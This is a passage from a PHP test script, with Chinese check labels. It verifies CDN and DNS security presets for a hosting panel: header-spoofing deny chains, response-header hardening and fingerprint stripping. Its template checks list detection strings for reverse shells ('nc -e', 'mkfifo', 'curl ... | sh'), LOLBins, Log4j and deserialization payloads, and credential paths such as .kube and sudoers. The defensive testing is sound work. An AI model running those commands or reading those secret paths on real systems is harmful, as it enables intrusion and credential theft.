	&& intval($edgeHardChain['models']['mark_add_header#csp']['force']) === 0);
ext_check('CDN 全局响应链补充 Cross-Origin-Opener-Policy 隔离跨源窗口',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_add_header#coop'])
	&& $edgeHardChain['models']['mark_add_header#coop']['attr'] === 'Cross-Origin-Opener-Policy'
	&& $edgeHardChain['models']['mark_add_header#coop']['val'] === 'same-origin-allow-popups'
	&& intval($edgeHardChain['models']['mark_add_header#coop']['force']) === 0);
ext_check('CDN 全局响应链补充 X-DNS-Prefetch-Control: off 降低 DNS 预取泄露',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_add_header#dnsprefetch'])
	&& $edgeHardChain['models']['mark_add_header#dnsprefetch']['attr'] === 'X-DNS-Prefetch-Control'
	&& $edgeHardChain['models']['mark_add_header#dnsprefetch']['val'] === 'off'
	&& intval($edgeHardChain['models']['mark_add_header#dnsprefetch']['force']) === 0);
ext_check('CDN 全局响应链剥离后端主机/缓存/WordPress/Drupal 指纹头',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_remove_header#backendserver'], $edgeHardChain['models']['mark_remove_header#servedby'],
		$edgeHardChain['models']['mark_remove_header#varnish'], $edgeHardChain['models']['mark_remove_header#drupalcache'],
		$edgeHardChain['models']['mark_remove_header#pingback'])
	&& $edgeHardChain['models']['mark_remove_header#backendserver']['attr'] === 'X-Backend-Server'
	&& $edgeHardChain['models']['mark_remove_header#servedby']['attr'] === 'X-Served-By'
	&& $edgeHardChain['models']['mark_remove_header#varnish']['attr'] === 'X-Varnish'
	&& $edgeHardChain['models']['mark_remove_header#drupalcache']['attr'] === 'X-Drupal-Cache'
	&& $edgeHardChain['models']['mark_remove_header#pingback']['attr'] === 'X-Pingback');
ext_check('CDN 全局响应链补充 Origin-Agent-Cluster 与 X-Download-Options',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_add_header#oac'], $edgeHardChain['models']['mark_add_header#download'])
	&& $edgeHardChain['models']['mark_add_header#oac']['attr'] === 'Origin-Agent-Cluster'
	&& $edgeHardChain['models']['mark_add_header#oac']['val'] === '?1'
	&& $edgeHardChain['models']['mark_add_header#download']['attr'] === 'X-Download-Options'
	&& $edgeHardChain['models']['mark_add_header#download']['val'] === 'noopen'
	&& intval($edgeHardChain['models']['mark_add_header#oac']['force']) === 0);
ext_check('CDN 全局响应链剥离 X-Cache/X-Cache-Lookup/X-Proxy-Cache/X-FastCGI-Cache 缓存拓扑头',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_remove_header#xcache'], $edgeHardChain['models']['mark_remove_header#xcachelookup'],
		$edgeHardChain['models']['mark_remove_header#proxycache'], $edgeHardChain['models']['mark_remove_header#fastcgicache'])
	&& $edgeHardChain['models']['mark_remove_header#xcache']['attr'] === 'X-Cache'
	&& $edgeHardChain['models']['mark_remove_header#xcachelookup']['attr'] === 'X-Cache-Lookup'
	&& $edgeHardChain['models']['mark_remove_header#proxycache']['attr'] === 'X-Proxy-Cache'
	&& $edgeHardChain['models']['mark_remove_header#fastcgicache']['attr'] === 'X-FastCGI-Cache');
ext_check('CDN 全局响应链剥离 X-Cache-Status/X-Cache-Key/X-Cache-Hits/X-Upstream/X-Upstream-Addr 拓扑头',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_remove_header#xcachestatus'], $edgeHardChain['models']['mark_remove_header#xcachekey'],
		$edgeHardChain['models']['mark_remove_header#xcachehits'], $edgeHardChain['models']['mark_remove_header#xupstream'],
		$edgeHardChain['models']['mark_remove_header#xupstreamaddr'])
	&& $edgeHardChain['models']['mark_remove_header#xcachestatus']['attr'] === 'X-Cache-Status'
	&& $edgeHardChain['models']['mark_remove_header#xcachekey']['attr'] === 'X-Cache-Key'
	&& $edgeHardChain['models']['mark_remove_header#xcachehits']['attr'] === 'X-Cache-Hits'
	&& $edgeHardChain['models']['mark_remove_header#xupstream']['attr'] === 'X-Upstream'
	&& $edgeHardChain['models']['mark_remove_header#xupstreamaddr']['attr'] === 'X-Upstream-Addr');
	ext_check('CDN 边缘预设写入版本标记用于后续升级迁移',
		isset($GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge_meta']['secpreset_cdn_version_v1']));
	$cdnFpMeta = method_exists($cdn, 'rulesMetaName') ? strval($cdn->rulesMetaName()) : '';
	ext_check('CDN 预设版本号固定为 V1 且写入规则内容指纹',
		$cdnFpMeta !== '' && strpos($cdnFpMeta, 'secpreset_cdn_rules_') === 0
		&& isset($GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge_meta']['secpreset_cdn_version_v1'])
		&& isset($GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge_meta'][$cdnFpMeta]));

	/* 模拟旧版边缘链（缺版本标记、旧规则内容）：再次应用应 editChain 刷新并触发同步 */
	unset($GLOBALS['ext_edge_state']['tables']['!sec_cdn_edge_meta']);
	unset($GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge_meta']);
	$GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge']['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'] = '^/(\\.git)$';
	$GLOBALS['ext_edge_calls'] = array();
	$GLOBALS['ext_api_calls'] = array();
	$GLOBALS['ext_handlers']['secpreset::applyToVhost'] = function ($args) {
		return array('ok' => true, 'changed' => false,
			'features' => array_fill_keys(array('anticc', 'sql', 'upload', 'vcs', 'env', 'backup', 'ip_rate', 'methods', 'scanners'), 'skipped'));
	};
	$rm = $cdn->apply('strict');
	$editSeen = array();
	foreach ($GLOBALS['ext_edge_calls'] as $call) {
		if ($call[0] === 'editChain') {
			$editSeen[] = $call[1] . ':' . (isset($call[2]['name']) ? $call[2]['name'] : '');
		}
	}
	$syncMig = 0;
	foreach ($GLOBALS['ext_api_calls'] as $c) {
		if ($c[0] === 'cdnPrimary' && $c[1] === 'sync_all') {
			++$syncMig;
		}
	}
	ext_check('CDN 边缘旧链缺少版本标记时 editChain 刷新并同步节点',
		is_array($rm) && !empty($rm['ok']) && !empty($rm['changed'])
		&& in_array('!sec_cdn_edge:secpreset_cdn_paths_v1', $editSeen, true)
		&& in_array('!sec_cdn_edge:secpreset_cdn_upload_v1', $editSeen, true)
		&& in_array('!sec_cdn_edge_resp:secpreset_cdn_resp_hardening_v1', $editSeen, true)
		&& strpos($GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge']['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'], '%2e%2e') !== false
		&& isset($GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge_meta']['secpreset_cdn_version_v1'])
		&& isset($rm['edge']['upload'], $rm['edge']['req_nocache'], $rm['edge']['exploit'], $rm['edge']['resp_hardening'])
		&& count($rm['edge']) === 16
		&& $syncMig === 1);

	/* 幂等重复：站点全 skipped、边缘链已存在、无新同步 */
	$GLOBALS['ext_api_calls'] = array();
	$GLOBALS['ext_handlers']['secpreset::applyToVhost'] = function ($args) {
		return array('ok' => true, 'changed' => false,
			'features' => array_fill_keys(array('anticc', 'sql', 'upload', 'vcs', 'env', 'backup', 'ip_rate', 'methods', 'scanners'), 'skipped'));
	};
	$r2 = $cdn->apply('strict');
	$syncCalls2 = 0;
	foreach ($GLOBALS['ext_api_calls'] as $c) {
		if ($c[0] === 'cdnPrimary' && $c[1] === 'sync_all') {
			++$syncCalls2;
		}
	}
	ext_check('CDN 预设重复应用幂等且不重复触发同步',
		is_array($r2) && !empty($r2['ok']) && empty($r2['changed']) && $syncCalls2 === 0);

	/* 固定版本 V1：仅规则指纹缺失（代码规则变化）也触发 editChain 刷新和同步 */
	$cdnFpName = method_exists($cdn, 'rulesMetaName') ? strval($cdn->rulesMetaName()) : '';
	$rmFp = null;
	$editFp = array();
	$syncFp = 0;
	if ($cdnFpName !== '') {
		unset($GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge_meta'][$cdnFpName]);
		$GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge']['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'] = '^/(\\.git)$';
		$GLOBALS['ext_edge_calls'] = array();
		$GLOBALS['ext_api_calls'] = array();
		$rmFp = $cdn->apply('strict');
		foreach ($GLOBALS['ext_edge_calls'] as $call) {
			if ($call[0] === 'editChain') {
				$editFp[] = $call[1] . ':' . (isset($call[2]['name']) ? $call[2]['name'] : '');
			}
		}
		foreach ($GLOBALS['ext_api_calls'] as $c) {
			if ($c[0] === 'cdnPrimary' && $c[1] === 'sync_all') {
				++$syncFp;
			}
		}
	}
	ext_check('CDN 固定版本 V1 下规则指纹缺失自动 editChain 刷新并同步',
		is_array($rmFp) && !empty($rmFp['ok']) && !empty($rmFp['changed'])
		&& in_array('!sec_cdn_edge:secpreset_cdn_paths_v1', $editFp, true)
		&& strpos($GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge']['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'], '%2e%2e') !== false
		&& $cdnFpName !== ''
		&& isset($GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge_meta'][$cdnFpName])
		&& isset($GLOBALS['ext_edge_state']['chains']['!sec_cdn_edge_meta']['secpreset_cdn_version_v1'])
		&& $syncFp === 1);

	/* 部分失败如实报告 */
	$GLOBALS['ext_edge_state'] = array('tables' => array(), 'chains' => array());
	$GLOBALS['ext_edge_calls'] = array();
	$GLOBALS['ext_api_calls'] = array();
	$GLOBALS['ext_handlers']['secpreset::applyToVhost'] = function ($args) {
		if ($args[0] === 'site2') {
			return array('ok' => false, 'changed' => false, 'features' => array('sql' => 'failed'), 'errors' => array('addChain failed'));
		}
		return array('ok' => true, 'changed' => true, 'features' => array('anticc' => 'applied'));
	};
	$rb = $cdn->apply('balanced');
	ext_check('CDN 部分站点失败时 ok=false 并记录失败站点',
		is_array($rb) && empty($rb['ok']) && intval($rb['sites_ok']) === 1
		&& intval($rb['sites_failed']) === 1
		&& strpos(implode(' ', $rb['errors']), 'site2') !== false);

	/* 关闭预设：不调用站点/同步 */
	$GLOBALS['ext_api_calls'] = array();
	$GLOBALS['ext_access_ctor'] = array();
	$GLOBALS['ext_edge_calls'] = array();
	$ro = $cdn->apply('off');
	ext_check('CDN 预设关闭时不遍历站点也不触发同步',
		is_array($ro) && !empty($ro['ok']) && empty($ro['changed'])
		&& count($GLOBALS['ext_api_calls']) === 0
		&& count($GLOBALS['ext_access_ctor']) === 0);

	/* 新建站点自动套用 */
	$GLOBALS['ext_api_calls'] = array();
	$GLOBALS['ext_setting_mode'] = '';
	$GLOBALS['ext_handlers']['secpreset::applyToVhost'] = array('ok' => true, 'changed' => true, 'features' => array('anticc' => 'applied'));
	$rn = $cdn->applyForNewVhost('newsite');
	ext_check('未启用 CDN 预设时新站不套用',
		is_array($rn) && empty($rn['enabled']) && count($GLOBALS['ext_api_calls']) === 0);
	$GLOBALS['ext_setting_mode'] = 'strict';
	$rn = $cdn->applyForNewVhost('newsite');
	$called = false;
	foreach ($GLOBALS['ext_api_calls'] as $c) {
		if ($c[0] === 'secpreset' && $c[1] === 'applyToVhost' && $c[2] === array('newsite', 'strict')) {
			$called = true;
		}
	}
	ext_check('启用 CDN 预设时新站自动套用对应 Web 档位',
		is_array($rn) && !empty($rn['enabled']) && !empty($rn['ok']) && $called);
}

/* ── 5. 接线源码检查 ── */
$vhostApi = (string) @file_get_contents($web . '/framework/api/vhost.api.php');
ext_check('建站成功后按 CDN 预设自动套用（失败不阻断）',
	strpos($vhostApi, "'cdnpreset', 'applyForNewVhost'") !== false
	&& strpos($vhostApi, 'catch (Throwable') !== false);
$ctl = (string) @file_get_contents($web . '/admin/control/security.ctl.php');
ext_check('后台安全控制器提供 CDN/DNS/全套预设动作与单事务保存',
	strpos($ctl, 'public function applyCdnPreset(') !== false
	&& strpos($ctl, 'public function applyDnsPreset(') !== false
	&& strpos($ctl, 'public function applyFullPreset(') !== false
	&& strpos($ctl, 'cdn_preset_mode') !== false
	&& strpos($ctl, 'dns_preset_mode') !== false
	&& strpos($ctl, "'cdnpreset', 'apply'") !== false
	&& strpos($ctl, "'dnspreset', 'apply'") !== false);
$tpl = (string) @file_get_contents($web . '/admin/view/default/security/add.html');
ext_check('安全页提供 CDN/DNS/全套严格预设按钮',
	strpos($tpl, 'a=applyCdnPreset') !== false
	&& strpos($tpl, 'a=applyDnsPreset') !== false
	&& strpos($tpl, 'a=applyFullPreset') !== false
	&& strpos($tpl, 'CDN 预设安全保护') !== false
	&& strpos($tpl, 'DNS 预设安全保护') !== false
	&& strpos($tpl, '全套严格防御') !== false);
ext_check('安全页文案说明 DNS 缓存污染与 CDN 污染头/全局响应防缓存',
	strpos($tpl, '缓存污染') !== false
	&& strpos($tpl, 'X-HTTP-Method-Override') !== false
	&& strpos($tpl, 'Set-Cookie') !== false);
ext_check('安全页文案说明 CDN 边缘危险上传/Cookie 绕过缓存/漏洞利用载荷',
	strpos($tpl, 'Cookie') !== false
	&& strpos($tpl, 'JNDI') !== false
	&& strpos($tpl, 'actuator') !== false
	&& strpos($tpl, 'X-Frame-Options') !== false);
ext_check('安全页文案说明防屏蔽/抗劫持、HSTS 与 DNS 禁动态更新',
	strpos($tpl, '防屏蔽') !== false
	&& strpos($tpl, 'HSTS') !== false
	&& strpos($tpl, 'allow-update') !== false
	&& strpos($tpl, 'Server') !== false);
ext_check('安全页文案说明 CDN X-Forwarded-Scheme/Ssl 校验与 Log4j 混淆',
	strpos($tpl, 'X-Forwarded-Scheme') !== false
	&& strpos($tpl, 'X-Forwarded-Ssl') !== false
	&& strpos($tpl, 'X-Original-Proto') !== false
	&& strpos($tpl, '::-j') !== false
	&& strpos($tpl, 'certutil') !== false);
ext_check('安全页文案说明 SQL 注释混淆与 X-Forwarded-Prefix 校验',
	strpos($tpl, '/**/') !== false
	&& strpos($tpl, 'X-Forwarded-Prefix') !== false
	&& strpos($tpl, 'pht/phtm/phps') !== false
	&& strpos($tpl, 'glob://') !== false);
ext_check('安全页文案说明 X-Forwarded-Protocol/X-Original-Method 与 SSTI/反序列化载荷',
	strpos($tpl, 'X-Forwarded-Protocol') !== false
	&& strpos($tpl, 'X-Original-Method') !== false
	&& strpos($tpl, 'FreeMarker') !== false
	&& strpos($tpl, 'ProcessBuilder') !== false
	&& strpos($tpl, '....//') !== false);
ext_check('安全页文案说明 .NET/Fastjson/docker.sock/IMDSv6 与 .kube/.docker 凭据拦截',
	strpos($tpl, 'BinaryFormatter') !== false
	&& strpos($tpl, 'TemplatesImpl') !== false
	&& strpos($tpl, 'docker.sock') !== false
	&& strpos($tpl, 'fd00:ec2::254') !== false
	&& strpos($tpl, '.kube') !== false
	&& strpos($tpl, '.docker') !== false
	&& strpos($tpl, '%c0%80') !== false);
ext_check('安全页文案说明 Webshell/pickle/三重编码/WEB-INF 与 X-Original-Scheme',
	strpos($tpl, 'Webshell') !== false
	&& strpos($tpl, 'pickle') !== false
	&& strpos($tpl, '%25252f') !== false
	&& strpos($tpl, 'WEB-INF') !== false
	&& strpos($tpl, 'X-Original-Scheme') !== false);
ext_check('安全页文案说明扩展扫描器 UA 与 shell -c/nc -e/管道下载载荷',
	strpos($tpl, 'katana') !== false
	&& strpos($tpl, 'httpx') !== false
	&& strpos($tpl, 'nc -e') !== false
	&& strpos($tpl, 'curl ... | sh') !== false);
ext_check('安全页文案说明 socat/LOLBins/error_log 与 Front-End-Https 校验',
	strpos($tpl, 'socat') !== false
	&& strpos($tpl, 'mshta') !== false
	&& strpos($tpl, 'Front-End-Https') !== false
	&& strpos($tpl, 'error_log') !== false);
ext_check('安全页文案说明版本注释 SQL/CRLF 头注入/PowerShell -c 与配置文件暴露',
	strpos($tpl, 'nginx.conf') !== false
	&& strpos($tpl, 'PowerShell -c') !== false
	&& strpos($tpl, '%0a') !== false
	&& strpos($tpl, '/*!50000') !== false);
ext_check('安全页文案说明 X-Forwarded-Path/X-Real-IP/X-Forwarded-Server 与 Permissions-Policy',
	strpos($tpl, 'X-Forwarded-Path') !== false
	&& strpos($tpl, 'X-Real-IP') !== false
	&& strpos($tpl, 'X-Forwarded-Server') !== false
	&& strpos($tpl, 'Permissions-Policy') !== false
	&& strpos($tpl, 'aced0005') !== false
	&& strpos($tpl, '7*7') !== false
	&& strpos($tpl, 'kubernetes') !== false
	&& strpos($tpl, 'X-Forwarded-For 非法地址校验') !== false
	&& strpos($tpl, 'containerd.sock') !== false
	&& strpos($tpl, 'crio.sock') !== false
	&& strpos($tpl, 'H4sIA') !== false
	&& strpos($tpl, 'frame-ancestors') !== false
	&& strpos($tpl, 'SQLite') !== false
	&& strpos($tpl, 'Forwarded 转发头') !== false
	&& strpos($tpl, 'mkfifo') !== false
	&& strpos($tpl, '%u0000') !== false
	&& strpos($tpl, 'Cross-Origin-Opener-Policy') !== false
	&& strpos($tpl, 'Fastjson @type') !== false
	&& strpos($tpl, '__proto__') !== false
	&& strpos($tpl, 'wp-config.php') !== false
	&& strpos($tpl, 'storage/logs') !== false
	&& strpos($tpl, 'COPY/MOVE') !== false
	&& strpos($tpl, 'dynamic-proxy') !== false
	&& strpos($tpl, 'Host 语法') !== false
	&& strpos($tpl, 'X-Client-IP') !== false
	&& strpos($tpl, 'zsh_history') !== false
	&& strpos($tpl, 'X-Original-Path') !== false
	&& strpos($tpl, 'BCEL') !== false
	&& strpos($tpl, 'sudoers') !== false
	&& strpos($tpl, 'svc/axd') !== false
	&& strpos($tpl, 'sftp.json') !== false
	&& strpos($tpl, 'REPORT/SEARCH/ACL') !== false
	&& strpos($tpl, 'X-Backend-Server') !== false
	&& strpos($tpl, 'X-Forwarded-Uri') !== false);
ext_check('安全页文案说明 ssh_host/ssl private/ConvertedClosure 与 X-Original-Domain/缓存拓扑头',
	strpos($tpl, 'ssh_host') !== false
	&& strpos($tpl, '/etc/ssl/private') !== false
	&& strpos($tpl, 'ConvertedClosure') !== false
	&& strpos($tpl, 'SerializableTypeWrapper') !== false
	&& strpos($tpl, 'X-Original-Domain') !== false
	&& strpos($tpl, 'X-Cache-Lookup') !== false);
ext_check('安全页文案说明 X-Envoy-Original-Path/X-Original-Request-URI/缓存拓扑头与新增暴露项',
	strpos($tpl, 'X-Envoy-Original-Path') !== false
	&& strpos($tpl, 'X-Original-Request-URI') !== false
	&& strpos($tpl, 'X-Cache-Status') !== false
	&& strpos($tpl, 'X-Upstream-Addr') !== false
	&& strpos($tpl, 'sshd_config') !== false
	&& strpos($tpl, 'actuator/gateway') !== false
	&& strpos($tpl, 'BadAttributeValueExpException') !== false
	&& strpos($tpl, 'tftp://') !== false);
ext_check('安全页文案说明 PURGE/BAN/X-Forwarded-Method/interest-cohort/备份归档与新反序列化拦截',
	strpos($tpl, 'PURGE/BAN') !== false
	&& strpos($tpl, 'X-Forwarded-Method') !== false
	&& strpos($tpl, 'interest-cohort=()') !== false
	&& strpos($tpl, 'backup.zip') !== false
	&& strpos($tpl, 'unserialize') !== false
	&& strpos($tpl, 'JtaTransactionManager') !== false);
ext_check('安全页文案说明 CDN 边缘 SQL 扫描/X-Forwarded-Context/_ignition 与 fscan/Thymeleaf',
	strpos($tpl, 'X-Forwarded-Context') !== false
	&& strpos($tpl, 'X-Script-Name') !== false
	&& strpos($tpl, '_ignition/execute-solution') !== false
	&& strpos($tpl, 'fscan') !== false
	&& strpos($tpl, 'Thymeleaf') !== false
	&& strpos($tpl, 'CDN 边缘 SQL 注入') !== false);
$bindApi = (string) @file_get_contents($web . '/framework/api/bind.api.php');
ext_check('BIND 生成器接入预设渲染与在线应用（含校验/重载）',
	strpos($bindApi, 'public function renderNamedConf') !== false
	&& strpos($bindApi, 'public function applySecurityPreset') !== false
	&& strpos($bindApi, 'dns_preset_mode') !== false
	&& strpos($bindApi, 'named-checkconf') !== false
	&& strpos($bindApi, 'reconfig') !== false
	&& strpos($bindApi, 'rate-limit') !== false);

$domainCtl = (string) @file_get_contents($web . '/vhost/control/domain.ctl.php');
ext_check('域名绑定/解绑后触发 Host 白名单刷新',
	substr_count($domainCtl, "'secpreset', 'refreshHostGuard'") >= 2);

$hostcdn = (string) @file_get_contents($web . '/admin/control/hostcdn.ctl.php');
ext_check('CDN 反向代理入口校验域名/目标/端口并清理 HTML 危险字符',
	strpos($hostcdn, 'ep_strip_html_chars') !== false
	&& strpos($hostcdn, 'FILTER_VALIDATE_IP') !== false
	&& strpos($hostcdn, '65535') !== false
	&& strpos($hostcdn, '目标地址格式不正确') !== false);

ext_check('严格/均衡 BIND 配置 auth-nxdomain/dnssec-validation 防投毒',
	strpos($strictConf, 'auth-nxdomain no;') !== false
	&& strpos($strictConf, 'dnssec-validation no;') !== false
	&& strpos($balancedConf, 'auth-nxdomain no;') !== false
	&& strpos($balancedConf, 'dnssec-validation no;') !== false
	&& strpos($offConf, 'auth-nxdomain') === false
	&& strpos($offConf, 'dnssec-validation') === false);
$cdnDeepPoison = array(
	'secpreset_cdn_poison_xfwduser_v1' => 'X-Forwarded-User',
	'secpreset_cdn_poison_xremoteuser_v1' => 'X-Remote-User',
	'secpreset_cdn_poison_xauthuser_v1' => 'X-Authenticated-User',
	'secpreset_cdn_poison_xwebauth_v1' => 'X-WEBAUTH-USER',
	'secpreset_cdn_poison_xclientcert_v1' => 'X-Forwarded-Client-Cert',
	'secpreset_cdn_poison_xsslclient_v1' => 'X-SSL-Client-S-DN',
	'secpreset_cdn_poison_xauthuserhdr_v1' => 'X-Auth-User',
	'secpreset_cdn_poison_xauthrequser_v1' => 'X-Auth-Request-User',
	'secpreset_cdn_poison_xfwdemail_v1' => 'X-Forwarded-Email',
	'secpreset_cdn_poison_xfwdpref_v1' => 'X-Forwarded-Preferred-Username',
	'secpreset_cdn_poison_xoriginip_v1' => 'X-Originating-IP',
	'secpreset_cdn_poison_xremoteip_v1' => 'X-Remote-IP',
	'secpreset_cdn_poison_xremoteaddr_v1' => 'X-Remote-Addr',
	'secpreset_cdn_poison_xproxyuserip_v1' => 'X-ProxyUser-Ip',
	'secpreset_cdn_poison_xorigfwd_v1' => 'X-Original-Forwarded-For',
);
$cdnDeepPoisonOk = true;
foreach ($cdnDeepPoison as $cname => $hname) {
	if (!isset($edgeChains[$cname]) || $edgeChains[$cname]['table'] !== '!sec_cdn_edge'
		|| $edgeChains[$cname]['arr']['action'] !== 'deny'
		|| !isset($edgeChains[$cname]['models']['acl_header'])
		|| $edgeChains[$cname]['models']['acl_header']['header'] !== $hname) {
		$cdnDeepPoisonOk = false;
	}
}
ext_check('CDN 边缘新增认证/客户端证书伪造头拦截链', $cdnDeepPoisonOk);
ext_check('CDN 全局响应链新增 CORP/CSP object-src 与代理指纹剥离',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_add_header#corp'], $edgeHardChain['models']['mark_remove_header#via'])
	&& $edgeHardChain['models']['mark_add_header#corp']['attr'] === 'Cross-Origin-Resource-Policy'
	&& $edgeHardChain['models']['mark_add_header#corp']['val'] === 'same-site'
	&& $edgeHardChain['models']['mark_remove_header#via']['attr'] === 'Via'
	&& $edgeHardChain['models']['mark_remove_header#pagespeed']['attr'] === 'X-Page-Speed'
	&& $edgeHardChain['models']['mark_remove_header#modpagespeed']['attr'] === 'X-Mod-Pagespeed'
	&& $edgeHardChain['models']['mark_remove_header#backend']['attr'] === 'X-Backend'
	&& $edgeHardChain['models']['mark_remove_header#sourcefiles']['attr'] === 'X-SourceFiles'
	&& $edgeHardChain['models']['mark_remove_header#servertiming']['attr'] === 'Server-Timing'
	&& $edgeHardChain['models']['mark_remove_header#xexception']['attr'] === 'X-Exception'
	&& $edgeHardChain['models']['mark_remove_header#xexceptionmsg']['attr'] === 'X-Exception-Message'
	&& $edgeHardChain['models']['mark_remove_header#xstacktrace']['attr'] === 'X-Stacktrace'
	&& $edgeHardChain['models']['mark_remove_header#xstacktrace2']['attr'] === 'X-Stack-Trace'
	&& $edgeHardChain['models']['mark_remove_header#xdebug']['attr'] === 'X-Debug'
	&& $edgeHardChain['models']['mark_remove_header#xdebugmsg']['attr'] === 'X-Debug-Message'
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'serial=()') !== false
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'bluetooth=()') !== false
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'identity-credentials-get=()') !== false
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'otp-credentials=()') !== false
	&& strpos($edgeHardChain['models']['mark_add_header#csp']['val'], "object-src 'none'") !== false
	&& strpos($edgeHardChain['models']['mark_add_header#csp']['val'], 'upgrade-insecure-requests') !== false
	&& strpos($edgeHardChain['models']['mark_add_header#csp']['val'], 'block-all-mixed-content') !== false);
ext_check('CDN 边缘路径规则拦截私钥/证书/密钥库暴露',
	isset($edgeChains['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'])
	&& strpos($edgeChains['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'], 'key|pem|p12|pfx|jks|keystore|kdbx|ovpn|ppk|mobileconfig') !== false);
$round133CdnHard = array(
	'mark_remove_header#xdebugtrace' => 'X-Debug-Trace',
	'mark_remove_header#xexceptiontrace' => 'X-Exception-Trace',
	'mark_remove_header#xerrorstack' => 'X-Error-Stack',
	'mark_remove_header#xphperror' => 'X-Php-Error',
	'mark_remove_header#xphperrormsg' => 'X-Php-Error-Message',
	'mark_remove_header#xphperrorfile' => 'X-Php-Error-File',
	'mark_remove_header#xphperrorline' => 'X-Php-Error-Line',
);
$round133CdnHardOk = is_array($edgeHardChain);
foreach ($round133CdnHard as $key => $attr) {
	if (!$round133CdnHardOk
		|| !isset($edgeHardChain['models'][$key])
		|| $edgeHardChain['models'][$key]['attr'] !== $attr
		|| $edgeHardChain['models'][$key]['val'] !== '.*') {
		$round133CdnHardOk = false;
	}
}
ext_check('CDN 全局响应链剥离调试堆栈/PHP 错误详情补充头', $round133CdnHardOk);

$round134CdnPoison = array(
	'secpreset_cdn_poison_remoteuser_v1' => 'Remote-User',
	'secpreset_cdn_poison_remoteemail_v1' => 'Remote-Email',
	'secpreset_cdn_poison_remotegroups_v1' => 'Remote-Groups',
	'secpreset_cdn_poison_xauthreqrefresh_v1' => 'X-Auth-Request-Refresh-Token',
	'secpreset_cdn_poison_xfwdrefresh_v1' => 'X-Forwarded-Refresh-Token',
);
$round134CdnPoisonOk = true;
foreach ($round134CdnPoison as $cname => $hname) {
	if (!isset($edgeChains[$cname]) || $edgeChains[$cname]['table'] !== '!sec_cdn_edge'
		|| $edgeChains[$cname]['arr']['action'] !== 'deny'
		|| !isset($edgeChains[$cname]['models']['acl_header'])
		|| $edgeChains[$cname]['models']['acl_header']['header'] !== $hname) {
		$round134CdnPoisonOk = false;
	}
}
ext_check('CDN 边缘新增认证代理身份/刷新令牌伪造头拦截链', $round134CdnPoisonOk);

$round134CdnIpHeaders = array(
	'secpreset_cdn_poison_trueclientip_v1' => 'True-Client-IP',
	'secpreset_cdn_poison_cfconnectingip_v1' => 'CF-Connecting-IP',
	'secpreset_cdn_poison_fastlyclientip_v1' => 'Fastly-Client-IP',
	'secpreset_cdn_poison_xclusterclientip_v1' => 'X-Cluster-Client-IP',
);
$round134CdnIpOk = true;
foreach ($round134CdnIpHeaders as $cname => $hname) {
	if (!isset($edgeChains[$cname])
		|| $edgeChains[$cname]['arr']['action'] !== 'deny'
		|| !isset($edgeChains[$cname]['models']['acl_header#present'], $edgeChains[$cname]['models']['acl_header#allow'])
		|| $edgeChains[$cname]['models']['acl_header#present']['header'] !== $hname
		|| $edgeChains[$cname]['models']['acl_header#allow']['header'] !== $hname
		|| strpos($edgeChains[$cname]['models']['acl_header#allow']['val'], '^') !== 0
		|| strpos($edgeChains[$cname]['models']['acl_header#allow']['val'], '[[:space:]]*') === false) {
		$round134CdnIpOk = false;
	}
}
ext_check('CDN 边缘校验 True-Client-IP/CF-Connecting-IP/Fastly-Client-IP/X-Cluster-Client-IP 合法性', $round134CdnIpOk);

$round134CdnHard = array(
	'mark_remove_header#xdebuginfo' => 'X-Debug-Info',
	'mark_remove_header#xdebugid' => 'X-Debug-Id',
	'mark_remove_header#xdebugdata' => 'X-Debug-Data',
	'mark_remove_header#xphpversion' => 'X-Php-Version',
	'mark_remove_header#xphpsapi' => 'X-Php-Sapi',
	'mark_remove_header#xexceptionfile' => 'X-Exception-File',
	'mark_remove_header#xexceptionline' => 'X-Exception-Line',
);
$round134CdnHardOk = is_array($edgeHardChain);
foreach ($round134CdnHard as $key => $attr) {
	if (!$round134CdnHardOk
		|| !isset($edgeHardChain['models'][$key])
		|| $edgeHardChain['models'][$key]['attr'] !== $attr
		|| $edgeHardChain['models'][$key]['val'] !== '.*') {
		$round134CdnHardOk = false;
	}
}
ext_check('CDN 全局响应链补充剥离调试信息/PHP 版本/异常文件行号头', $round134CdnHardOk);
ext_check('安全页文案说明新增认证代理/IP 合法性校验与调试信息剥离',
	strpos($tpl, 'Remote-User/Remote-Email/Remote-Groups') !== false
	&& strpos($tpl, 'True-Client-IP/CF-Connecting-IP/Fastly-Client-IP/X-Cluster-Client-IP') !== false
	&& strpos($tpl, 'X-Debug-Info/X-Debug-Id/X-Debug-Data') !== false);

$round135CdnPoison = array(
	'secpreset_cdn_poison_xarrclientcert_v1' => 'X-ARR-ClientCert',
	'secpreset_cdn_poison_xarrclientcertchain_v1' => 'X-ARR-ClientCertChain',
	'secpreset_cdn_poison_cfaccessemail_v1' => 'Cf-Access-Authenticated-User-Email',
	'secpreset_cdn_poison_cfaccessuserid_v1' => 'Cf-Access-Authenticated-User-Id',
	'secpreset_cdn_poison_cfaccessjwt_v1' => 'Cf-Access-Jwt-Assertion',
	'secpreset_cdn_poison_xappengineemail_v1' => 'X-Appengine-User-Email',
